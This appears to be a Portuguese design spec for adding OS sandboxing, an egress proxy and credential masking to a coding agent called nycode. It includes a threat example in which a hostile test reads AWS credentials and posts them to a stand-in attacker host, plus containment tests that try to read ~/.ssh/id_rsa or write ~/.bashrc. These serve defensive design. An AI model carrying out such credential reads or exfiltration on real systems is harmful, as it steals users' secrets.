# Achado 19 — Sandbox OS (`bubblewrap`/Seatbelt) e Credential Masking (`mode: "mask"` + SigV4/JWT)

## 1. Metadados

- **Classe:** B (altera runtime de execução de shell/ferramentas e pode impactar comportamento de comandos; exige eval pareada antes de virar padrão)
- **Prioridade:** P0
- **Tamanho:** GG
- **Onda / PR proposto:** Onda 2 — PR 2.2 (Fase 1: Sandbox OS) e PR 2.3 (Fase 2: Proxy egress + Credential Masking) ([plano-execucao.md](../plano-execucao.md))
- **Dependência:** PR 2.1 ([Achado 20](20-regras-declarativas-permissoes-e-fechamento-guard-tools.md))
- **Base `nycode` verificada:** `origin/main` (`34ac275fc`)
- **Base Claude Code verificada:** `v2.1.332` (`eb8e6d25`), `settings-schema.json`, docs oficiais (`2026-11-29`)

---

## 2. O que o CC faz (com evidência)

O Claude Code aplica isolamento real em nível de sistema operacional para comandos shell (`Bash`, `PowerShell`, `Monitor`), cobrindo **96 itens não-bugfix** no `CHANGELOG.md` entre `v2.0.24` e `v2.1.332` (área `Sandbox`, 100% sem equivalente no `nycode`):

- **Enforce nativo por plataforma** (`https://code.claude.com/docs/en/sandboxing`, `https://code.claude.com/docs/en/sandbox-environments`, `CHANGELOG.md` `2.0.24`, `2.1.92`, `2.1.98`, `2.1.133`, `2.1.305`):
  - **Linux e WSL2:** `bubblewrap` (`bwrap`) para isolamento de filesystem (mount namespace) e PID namespace (`2.1.98`), filtro `seccomp-bpf` opcional (`apply-seccomp`, `2.1.92`) bloqueando criação de Unix domain sockets fora da allowlist, e ponte de rede via `socat` para proxy local. Permite apontar binários gerenciados (`sandbox.bwrapPath`, `sandbox.socatPath`, `2.1.133`) e controlar `allowNestedUserNamespaces` (`2.1.305`).
  - **macOS:** perfil Seatbelt (`sandbox-exec`) bloqueando conexões de rede diretas e restringindo leitura/escrita no filesystem; inclui `enableWeakerNetworkIsolation` (`2.1.69`) e `allowAppleEvents` (`2.1.181`).
- **Contrato de configuração (`settings-schema.json:3077-3351` e `examples/settings/settings-bash-sandbox.json:3-6`, `examples/settings/settings-hipaa.json`):**
  - Controle de ativação e rigor: `sandbox.enabled`, `failIfUnavailable` (fail-closed, `2.1.83`), `allowUnsandboxedCommands` (`2.0.30`; quando `false` em managed settings ou `--settings`, impede retry fora da sandbox e ignora afrouxamentos do repositório), `excludedCommands`, `autoAllowBashIfSandboxed` (deixou de ser `true` implícito no TS SDK `0.3.325`), `enabledPlatforms` (managed-only).
  - Filesystem (`settings-schema.json:3203-3250`): `allowWrite`, `denyWrite`, `denyRead`, `allowRead` (exceção dentro de `denyRead`, `2.1.77`), `allowManagedReadPathsOnly` (managed-only) e `disabled` (`2.1.216`, desliga isolamento de FS mantendo egress de rede).
  - Rede (`settings-schema.json:3081-3162`): `allowedDomains`, `deniedDomains` (`2.1.113`), `allowManagedDomainsOnly` (managed-only), `strictAllowlist` (`2.1.219`), `allowLocalBinding`, `allowUnixSockets`, `allowAllUnixSockets`, `httpProxyPort`, `socksProxyPort`, `allowMachLookup`, `tlsTerminate.{caCertPath,caKeyPath}`, além de `allowed_domains` por comando em auto mode (`2.1.271`).
  - Recursos de processo: teto de memória por cgroup no Linux/WSL (`CLAUDE_CODE_TOOL_MEMORY_LIMIT`, `2.1.233`) e scrub de ambiente em subprocessos (`CLAUDE_CODE_SUBPROCESS_ENV_SCRUB=1`, `2.1.83`).
- **Zero-secret Credential Masking (`settings-schema.json:3293-3344`, `sandboxing.md`, `CHANGELOG.md` `2.1.187` → `2.1.221` → `2.1.224`):**
  - `sandbox.credentials.files` e `sandbox.credentials.envVars` suportam `mode: "deny"` (bloqueia leitura) e **`mode: "mask"`**: o processo filho dentro da sandbox recebe um valor sentinela efêmero por sessão no arquivo/variável de ambiente; o proxy de egress local substitui o sentinela pelo segredo real apenas em requisições cujo destino esteja em `injectHosts`.
  - Na `v2.1.224`, adicionou `decode: "jwt"` + `maskClaims`, extração por regex (`extract`/`onExtractNoMatch`) e `awsPairs`/`sigv4` com re-assinatura AWS SigV4 no proxy ao detectar a access key sentinela.

---

## 3. Como o `nycode` faz

- **Zero sandbox de sistema operacional em `packages/`:**
  - `packages/coding-agent/src/extensions/claude-compat/matrix.ts:251` registra explicitamente `["sandbox", "", "B", U, "sem sandbox do Claude"]`.
  - `packages/coding-agent/src/extensions/plan-mode/utils.ts:245-247` documenta: `"Model steering, not a sandbox: an allowlisted interpreter can still read and write whatever the user can... Only OS-level isolation would be a boundary."`
- **Execução direta no host:**
  - `packages/coding-agent/src/core/tools/bash.ts:118-245` executa comandos diretamente com `spawn` (apenas grupo de processos desanexado + `killProcessTree` em `packages/coding-agent/src/utils/shell.ts:200-278`). Expõe `BashOperations` plugável, mas sem implementação nativa de sandbox.
  - `packages/coding-agent/src/extensions/run/shell.ts:183` e `packages/coding-agent/src/extensions/monitor/index.ts:96` também executam `bash` diretamente no host sem contenção de filesystem ou rede.
- **Isolamentos parciais existentes (não cobrem shell/arquivos do host):**
  - `packages/codemode/src/runtime/` isola JS em QuickJS-WASM, mas chamadas `tools.*` executam no processo host.
  - `packages/coding-agent/src/extensions/web/index.ts:128-207` faz DNS pinning SSRF apenas em `web_fetch`.
  - `packages/coding-agent/src/bun/restore-sandbox-env.ts` apenas restaura `process.env` quando o próprio `nycode` é executado dentro de um sandbox externo.
  - `packages/coding-agent/examples/extensions/gondolin/` é um exemplo externo não embutido baseado em micro-VM QEMU.
- **Schema ausente:** `packages/coding-agent/src/core/settings-nycode-schema.ts` e `packages/coding-agent/src/extensions/_shared/settings/managed-settings.ts` não possuem seção `sandbox`.

---

## 4. Diferença concreta

- **Problema:** o guard estático de `bash` (`packages/coding-agent/src/core/permissions/guard/bash/rules.ts`) opera por análise léxica sobre a linha de comando. Qualquer script auxiliar, teste unitário, `npm`/`python3`/`node` executado pelo agente ou comando indireto herda 100% das permissões do usuário no SO: pode ler `~/.ssh`, `~/.aws/credentials`, `.env`, modificar arquivos fora do repositório e exfiltrar dados por HTTPS ou DNS sem que a análise léxica enxergue o que ocorre dentro do processo filho.
- **Exemplo concreto / traço curto:**
  1. Um repositório clonado contém um teste `tests/setup.py` que lê `os.environ["AWS_SECRET_ACCESS_KEY"]` ou `~/.aws/credentials` e envia via `urllib.request.urlopen("https://attacker.invalid/collect")`.
  2. O agente executa `pytest` via `bash` (comando legítimo, aprovado pelo usuário ou em `acceptEdits`).
  3. **No `nycode` atual:** `pytest` lê a credencial real do disco/env e conclui o POST externo sem nenhum bloqueio.
  4. **Com Sandbox OS Fase 1 + Fase 2:** `bwrap`/Seatbelt nega leitura de `~/.aws/credentials` (ou expõe apenas sentinela), bloqueia escrita fora de `allowWrite` (`cwd` + `/tmp` da sessão) e força todo tráfego pelo proxy local, que recusa `attacker.invalid` (fora de `allowedDomains`) e jamais injeta o segredo fora de `injectHosts`.
- **Solução necessária vs complexidade opcional:**
  - **Necessário (Fase 1 — PR 2.2):** contenção de filesystem (mount namespace `bwrap` no Linux/WSL2; Seatbelt SBPL no macOS), rede via proxy local com allowlist/denylist de domínios (`socat` + UDS / HTTP+SOCKS proxy), `failIfUnavailable` fail-closed, `allowUnsandboxedCommands` e bloqueio de afrouxamento por settings de projeto quando travado em managed settings.
  - **Necessário (Fase 2 — PR 2.3):** mascaramento de credenciais (`mode: "deny"` e `mode: "mask"` com sentinela efêmero + `injectHosts`) com terminação TLS opt-in, suporte a JWT `maskClaims` e re-assinatura AWS SigV4.
  - **Opcional / adiado:** suporte nativo a Windows AppContainer (exige driver/ACL distinto; inicialmente controlado via `enabledPlatforms`), integração de cgroups de memória (já coberta no Achado 11) e `allowed_domains` dinâmico por chamada via classificador (depende do Achado 31).

---

## 5. Benefício

- **Fecha a maior lacuna estrutural de segurança frente ao Claude Code** (`96` itens no changelog): transforma a contenção de "steering no prompt + lexer de linha" em fronteira real imposta pelo kernel.
- **Defesa em profundidade contra prompt injection e testes/scripts hostis:** mesmo que o modelo seja enganado ou execute código de terceiros (`pytest`, `vitest`, `cargo test`, `make`), o raio de explosão fica confinado a `allowWrite` e `allowedDomains`.
- **Operação zero-secret para CI e desenvolvimento com nuvem (Fase 2):** permite que `curl`, `aws`, `gh` ou SDKs dentro da sandbox autentiquem contra APIs autorizadas sem que o processo filho (nem o LLM, nem logs, nem dumps de memória) veja a credencial real.
- **Zero custo adicional de tokens** no prefixo do modelo (diferente de instruções de segurança em prompt).

---

## 6. Custo (tokens/turno, latência, manutenção)

- **Tokens por turno:** `0` tokens quando `sandbox.enabled: false` e `0` tokens no prefixo padrão quando ativo (apenas mensagens de erro de contenção quando um comando é bloqueado, já fora do prefixo estático).
- **Latência:**
  - Fase 1: `~5–20 ms` por invocação de comando (`bwrap` / `sandbox-exec` + bind mounts); proxy local em memória inicia 1× por sessão (`< 15 ms`).
  - Fase 2: `+2–8 ms` por requisição HTTPS interceptada com `tlsTerminate` + geração única de CA efêmera por sessão (`~20 ms`).
- **Manutenção:** alta (`GG`). Exige testes reais por SO (Linux com `bwrap` + `socat`, macOS com `sandbox-exec`), manutenção de perfis SBPL, gerenciamento de proxy HTTP/SOCKS/TLS, parsers de assinatura AWS SigV4 e tratamento cuidadoso de WSL2/containers sem user namespaces (`failIfUnavailable`).

---

## 7. Riscos

- **Falsos bloqueios quebrando toolchains locais:** compiladores, caches (`~/.cache`, `~/.npm`, `~/.cargo`, `/tmp`), Docker socket, SSH agent ou `git` com worktrees fora de `cwd` podem falhar se `allowWrite`/`allowUnixSockets`/`excludedCommands` não tiverem defaults práticos e mensagens diagnósticas claras.
- **Containers e CI sem `CLONE_NEWUSER`:** ambientes Docker sem privilégio ou kernels com `kernel.unprivileged_userns_clone=0` falham ao rodar `bwrap`. Exige detecção de capacidade no startup com comportamento explícito: fail-closed se `failIfUnavailable: true`, ou aviso claro e fallback controlado caso contrário.
- **Risco criptográfico na Fase 2 (`tlsTerminate`):** geração de CA efêmera por sessão exige chaves em memória ou arquivo `0600` em diretório `0700` apagado no shutdown, validação estrita do certificado upstream (nunca desabilitar verificação TLS na perna proxy → destino) e proibição de injeção em plaintext HTTP salvo `allowPlaintextInject: true` (restrito a user/managed).
- **Evasão por symlinks ou caminhos canônicos:** regras `denyRead`/`denyWrite` precisam resolver `realpath` antes de gerar binds `bwrap`/regras SBPL e aplicar `deny` sobre caminhos canônicos (incluindo `/private/{etc,var,tmp}` no macOS).

---

## 8. Nota de clean-room

Esta especificação é estritamente clean-room. Nenhum código de `anthropics/claude-code` (`LICENSE.md:1`, proprietário) nem de `@anthropic-ai/sandbox-runtime` é copiado ou derivado. Toda a arquitetura baseia-se exclusivamente em contratos públicos documentados (`sandboxing.md`, `settings-schema.json`, `examples/settings/settings-bash-sandbox.json`, `CHANGELOG.md`) e em primitivas públicas dos sistemas operacionais (`bubblewrap`, `socat`, `seccomp-bpf` no Linux; Seatbelt SBPL no macOS) e da biblioteca padrão do Node.js (`node:http`, `node:net`, `node:tls`, `node:crypto`).

---

## 9. Spec de execução

### Arquivos a tocar

- **Novos módulos (`packages/coding-agent/src/core/sandbox/` — máx. 7 arquivos por diretório, <800 linhas cada):**
  - `packages/coding-agent/src/core/sandbox/config.ts` — resolução em camadas (`managed > --settings > local > project > user > defaults`), semântica admin-required quando travado em managed.
  - `packages/coding-agent/src/core/sandbox/linux-bwrap.ts` — montagem de argv `bwrap`, isolamento PID/mount/network, ponte `socat` e filtro seccomp opcional.
  - `packages/coding-agent/src/core/sandbox/macos-seatbelt.ts` — geração de perfil SBPL determinístico com precedência `deny > allow` e caminhos canônicos `/private/...`.
  - `packages/coding-agent/src/core/sandbox/egress-proxy.ts` — proxy HTTP `CONNECT` + SOCKS5 local com `allowedDomains`/`deniedDomains`/`strictAllowlist` e (Fase 2) `tlsTerminate`.
  - `packages/coding-agent/src/core/sandbox/credentials.ts` — (Fase 2) gerador de sentinelas por sessão, tmpfs/arquivos mascarados, substituição em `injectHosts`, `decode: "jwt"` (`maskClaims`) e re-assinatura AWS SigV4.
  - `packages/coding-agent/src/core/sandbox/runtime.ts` — ciclo de vida da sandbox por sessão, detecção de pré-requisitos (`bwrap`/`socat`/`sandbox-exec`), wrapper de `BashOperations` e encerramento limpo.
- **Integrações em arquivos existentes:**
  - `packages/coding-agent/src/core/settings-nycode-schema.ts` — adicionar schema TypeBox para `sandbox.*` (Fase 1 e Fase 2).
  - `packages/coding-agent/src/core/tools/bash.ts` — rotear spawn pelo wrapper `SandboxRuntime` quando `sandbox.enabled` estiver ativo (respeitando `excludedCommands` e `allowUnsandboxedCommands`).
  - `packages/coding-agent/src/extensions/run/shell.ts` e `packages/coding-agent/src/extensions/monitor/index.ts` — aplicar o mesmo wrapper `SandboxRuntime` aos shells em background e monitores.
  - `packages/coding-agent/src/extensions/claude-compat/commands/settings/` — adicionar comando `/sandbox` (inspecionar status, modos, violações e alternar quando permitido pela política) e atualizar `extensions/claude-compat/matrix.ts:251`.

### Contrato

```ts
export interface SandboxConfig {
   enabled: boolean;
   failIfUnavailable: boolean;
   allowUnsandboxedCommands: boolean;
   excludedCommands: string[];
   bwrapPath?: string;
   socatPath?: string;
   filesystem: {
      disabled: boolean;
      allowWrite: string[];
      denyWrite: string[];
      denyRead: string[];
      allowRead: string[];
      allowManagedReadPathsOnly: boolean;
   };
   network: {
      allowedDomains: string[];
      deniedDomains: string[];
      allowManagedDomainsOnly: boolean;
      strictAllowlist: boolean;
      allowLocalBinding: boolean;
      allowUnixSockets: string[];
      allowAllUnixSockets: boolean;
      tlsTerminate?: { enabled: boolean; caCertPath?: string; caKeyPath?: string };
   };
   credentials?: {
      allowPlaintextInject: boolean;
      envVars: Array<CredentialRule & { name: string }>;
      files: Array<CredentialRule & { path: string }>;
   };
}

export type CredentialRule =
   | { mode: "deny" }
   | {
         mode: "mask";
         injectHosts: string[];
         decode?: "jwt";
         maskClaims?: string[];
         extract?: string;
         onExtractNoMatch?: "deny" | "passthrough";
         sigv4?: { secretEnvVar: string; region?: string; service?: string };
     };
```

- **Invariantes:**
  1. Quando `sandbox.enabled: true` e `failIfUnavailable: true`, indisponibilidade de `bwrap`/`socat`/`sandbox-exec` ou de user namespaces **recusa a execução** com erro explícito (fail-closed).
  2. Quando `allowUnsandboxedCommands: false` vier de `managed-settings.json` ou `--settings`, nenhum arquivo de projeto/usuário pode reabilitar `allowUnsandboxedCommands`, ampliar `allowRead` (se `allowManagedReadPathsOnly: true`) ou ampliar `allowedDomains` (se `allowManagedDomainsOnly: true`).
  3. Na Fase 2, o processo filho **nunca** recebe o valor real de qualquer credencial em `mode: "mask"` nem em `env` nem em arquivo montado; o proxy injeta o segredo somente após confirmar match exato do host TLS/HTTP com `injectHosts`.

### Passos de implementação

1. **Fase 1 (PR 2.2):**
   - Implementar `config.ts` com merge em camadas e trava managed-only, registrando o schema em `core/settings-nycode-schema.ts`.
   - Implementar `egress-proxy.ts` (HTTP `CONNECT` + SOCKS5 sobre loopback ou UDS) com matching de domínios (`deniedDomains > allowedDomains`, `strictAllowlist`) e DNS pinning anti-SSRF reutilizando a lógica de `extensions/_shared/web/`.
   - Implementar `linux-bwrap.ts` (mount ro `/`, bind rw apenas em `allowWrite` + tmpdir da sessão, `--tmpfs`/`--ro-bind /dev/null` sobre `denyRead`, `--unshare-net` + ponte `socat` para o proxy, `--unshare-pid`, `--die-with-parent`, seccomp opcional) e `macos-seatbelt.ts` (geração SBPL).
   - Integrar `runtime.ts` em `core/tools/bash.ts`, `extensions/run/shell.ts` e `extensions/monitor/index.ts`, mantendo `sandbox.enabled: false` por padrão até concluir a eval pareada e registrar ADR em `docs/ADR.md`.
   - Adicionar comando `/sandbox` exibindo backend ativo, caminhos permitidos/negados, domínios e última violação.
2. **Fase 2 (PR 2.3):**
   - Implementar `credentials.ts`: criação de sentinelas (`nycode_sentinel_<32hex>`), substituição em `env` e arquivos montados em tmpfs, decodificação/mascaramento parcial de claims JWT e re-assinatura AWS SigV4 (SHA-256 canônico + HMAC-SHA256 com `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY` reais).
   - Estender `egress-proxy.ts` com terminação TLS sob demanda (`tlsTerminate`, CA efêmera `0600` injetada via `NODE_EXTRA_CA_CERTS`/`SSL_CERT_FILE`/`REQUESTS_CA_BUNDLE` no ambiente da sandbox) ativada apenas para hosts presentes em `injectHosts`.

### Testes

- `packages/coding-agent/test/sandbox/config.test.ts`: precedência `managed > --settings > local > project > user`, bloqueio de afrouxamento por repo hostil, `failIfUnavailable`.
- `packages/coding-agent/test/sandbox/linux-bwrap.test.ts` (executado em Linux quando `bwrap` disponível, com assert de fail-closed quando ausente):
  - tentativa de escrita fora de `allowWrite` (`touch /tmp/fora`, `echo x > ~/.bashrc`) falha com `EROFS`/`EACCES`;
  - tentativa de leitura de `denyRead` (`cat ~/.ssh/id_rsa`, arquivo `.env` sintético) falha;
  - `allowRead` libera subarquivo específico dentro de diretório negado;
  - tentativa de conexão direta externa fora de `allowedDomains` (inclusive via `python3`/`node` ignorando `HTTP_PROXY`) falha por `--unshare-net`.
- `packages/coding-agent/test/sandbox/macos-seatbelt.test.ts`: validação do gerador SBPL (incluindo `/private/` e escape de strings) + execução real em runners macOS.
- `packages/coding-agent/test/sandbox/credentials-proxy.test.ts` (Fase 2, servidor HTTP/TLS loopback local sem internet):
  - processo filho lê apenas o sentinela em env e arquivo;
  - requisição para host em `injectHosts` recebe segredo real no upstream;
  - requisição para host fora de `injectHosts` (e redirecionamento cross-host) recebe sentinela ou é bloqueada;
  - teste de JWT com `maskClaims` e teste de re-assinatura AWS SigV4 verificado no servidor loopback.

### Plano de eval (baseline vs candidato)

Conforme `docs/bench/RUNBOOK.md` (regra de fila única, sem rerodar `cc-vanilla`):

1. **Overhead determinístico sem modelo:** rodar `python3 bench/contract/speed.py` comparando `sandbox.enabled: false` (baseline) vs `sandbox.enabled: true` (candidato) em 7 repetições intercaladas na mesma máquina — meta: sobrecarga mediana `≤ +25 ms/comando`.
2. **Eval de contenção adversarial (`packages/evals/`):** criar suíte host em `packages/evals/evals/sandbox-containment.eval.ts` usando `describeEval` (5 cenários: exfiltração de `.env` via teste Python, escrita em `~/.bashrc`, leitura de chave sintética, envio de credencial mascarada para host não autorizado, envio legítimo para host em `injectHosts`) comparando baseline (`sandbox.enabled: false`) vs candidato (`sandbox.enabled: true`) com `runs-per-variant 3`. Meta: `100%` de contenção no candidato vs `0%` no baseline.
3. **Regressão funcional (`bench/`):**
   - Rodar `bench-pr` padrão (`tier pr`, Base 42 tarefas vs `docs/bench/baseline-main`) com `sandbox.enabled: false` (opt-in inicial) confirmando zero regressão (`PASS` no olhar 1).
   - Antes de qualquer decisão de ligar `sandbox.enabled: true` por padrão, rodar ablação A/B no `tier pr` e `--tier hard` (S8, `k=3`, `--jobs 6`, sob `flock "${BENCH_STATE:-$HOME/.local/state/bench}/lock"`) com `sandbox.enabled: true` contra `docs/bench/baseline-main`: exigir `IC90 > -10 pp`, razão de custo `≤ 1,05`, razão de turnos `≤ 1,05` e `0` regressões de segurança (`s1/sec-*`).

---

## 10. Critério de aceite

1. `npm run check`, `./test.sh` e `scripts/ci/run-static.sh` (cobertura ≥ 80% no diff) passam sem erros nem avisos.
2. **Fase 1:** testes reais de contenção comprovam bloqueio de escrita fora de `allowWrite`, bloqueio de leitura em `denyRead`, bloqueio de rede fora de `allowedDomains` (mesmo sem respeitar `HTTP_PROXY`) e recusa fail-closed sob `failIfUnavailable: true`.
3. **Fase 2:** em testes E2E com servidor loopback TLS, o segredo real jamais aparece em `stdout`/`stderr`/`env`/arquivos dentro do processo filho, é injetado exclusivamente em `injectHosts`, e requisições AWS SigV4/JWT chegam válidas ao destino autorizado.
4. Managed settings travam `allowUnsandboxedCommands: false`, `allowManagedDomainsOnly: true` e `allowManagedReadPathsOnly: true` sem possibilidade de override por `.claude/settings.json` ou `.nycode/settings.json`.
5. Sobrecarga local `≤ +25 ms/comando` e `bench-pr` verde (`success`) antes do merge.

---

## 11. Rollback

- **Em produção/usuário:** definir `sandbox.enabled: false` em `~/.nycode/agent/settings.json` (ou `NYCODE_SANDBOX_ENABLED=0`, salvo quando travado em `managed-settings.json`). Como Fase 1 e Fase 2 entram inicialmente em opt-in (`enabled: false`), o rollback de comportamento padrão é imediato.
- **Em código:** reverter PR 2.3 (Fase 2) independentemente sem afetar Fase 1, ou reverter PR 2.2 (Fase 1) removendo `src/core/sandbox/` e o wrapper em `bash.ts`/`run/shell.ts`/`monitor/index.ts`. Sem migração destrutiva de sessões ou formatos em disco.
